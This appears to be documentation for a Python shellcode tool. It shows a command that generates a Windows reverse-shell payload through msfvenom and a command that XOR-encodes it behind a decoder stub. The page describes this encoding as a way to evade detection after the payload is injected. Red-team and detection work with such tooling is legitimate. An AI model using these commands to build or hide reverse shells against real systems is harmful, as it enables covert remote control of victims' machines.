# create shellcode

## Payloads with msfvenom

You can create your payloads with the [metasploit framework](https://github.com/rapid7/metasploit-framework). Please make sure your msf binary directory is included to `%PATH%`

`python shencode.py create --cmd="-p windows/shell_reverse_tcp LHOST=127.0.0.1 LPORT=4443 -f raw -o payload.bin"`

## Polymorphic Payload

```python
python shencode.py create --xor-stub -f xor-encoded.raw -o output.raw --xor-key 63
```

The polymorphic feature provides a multi layer protection from evasion:

1. The raw payload will be encoded by `XOR` with your custom key
2. The encoded payload will be appended to the `XOR`-decoder-stub[^1]
3. Your custom key will be replaced in the stub and appended to EOF
4. The final shellcode will be written to disc

After injection, the stub will decode your payload bitwise, until a NULL-byte is found.

![2024-250-Animation](https://github.com/user-attachments/assets/355003af-628b-4e09-ab36-03167ca5e9f7)

Once the decoding is done, your payload will be executed.

[^1]: the stub is based on Ray Doyles work [check this article](https://www.doyler.net/security-not-included/shellcode-xor-encoder-decoder)
